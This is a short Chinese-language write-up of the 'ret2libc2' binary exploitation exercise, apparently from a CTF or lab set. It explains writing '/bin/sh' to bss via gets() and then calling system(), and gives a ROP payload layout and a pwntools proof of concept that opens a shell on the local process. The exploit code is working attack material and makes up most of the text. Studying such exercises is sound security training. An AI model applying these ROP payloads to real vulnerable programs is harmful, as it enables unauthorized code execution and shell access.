# 漏洞分析报告: ret2libc2

## 漏洞类型
**ret2libc Stage 2** - 已知system地址, 但没有"/bin/sh"字符串

## 分析
- 程序有 `system@plt` 但没有 `/bin/sh` 字符串
- 需要自己写入 `/bin/sh` 到已知地址

## 利用方法
1. 使用 `gets()` 写入 `/bin/sh` 到 bss
2. 调用 `system(bss_addr)`

## Payload结构
```
[padding][gets@plt][pop_ret][bss_addr][system@plt][fake_ret][bss_addr]
```

## PoC
```python
from pwn import *
p = process('./ret2libc2')
payload = flat(['A'*112, 0x08048460, 0x0804843d, 0x0804a080, 0x08048490, 0xdeadbeef, 0x0804a080])
p.sendline(payload)
p.sendline(b'/bin/sh\x00')
p.interactive()
```

## 难度: 中级
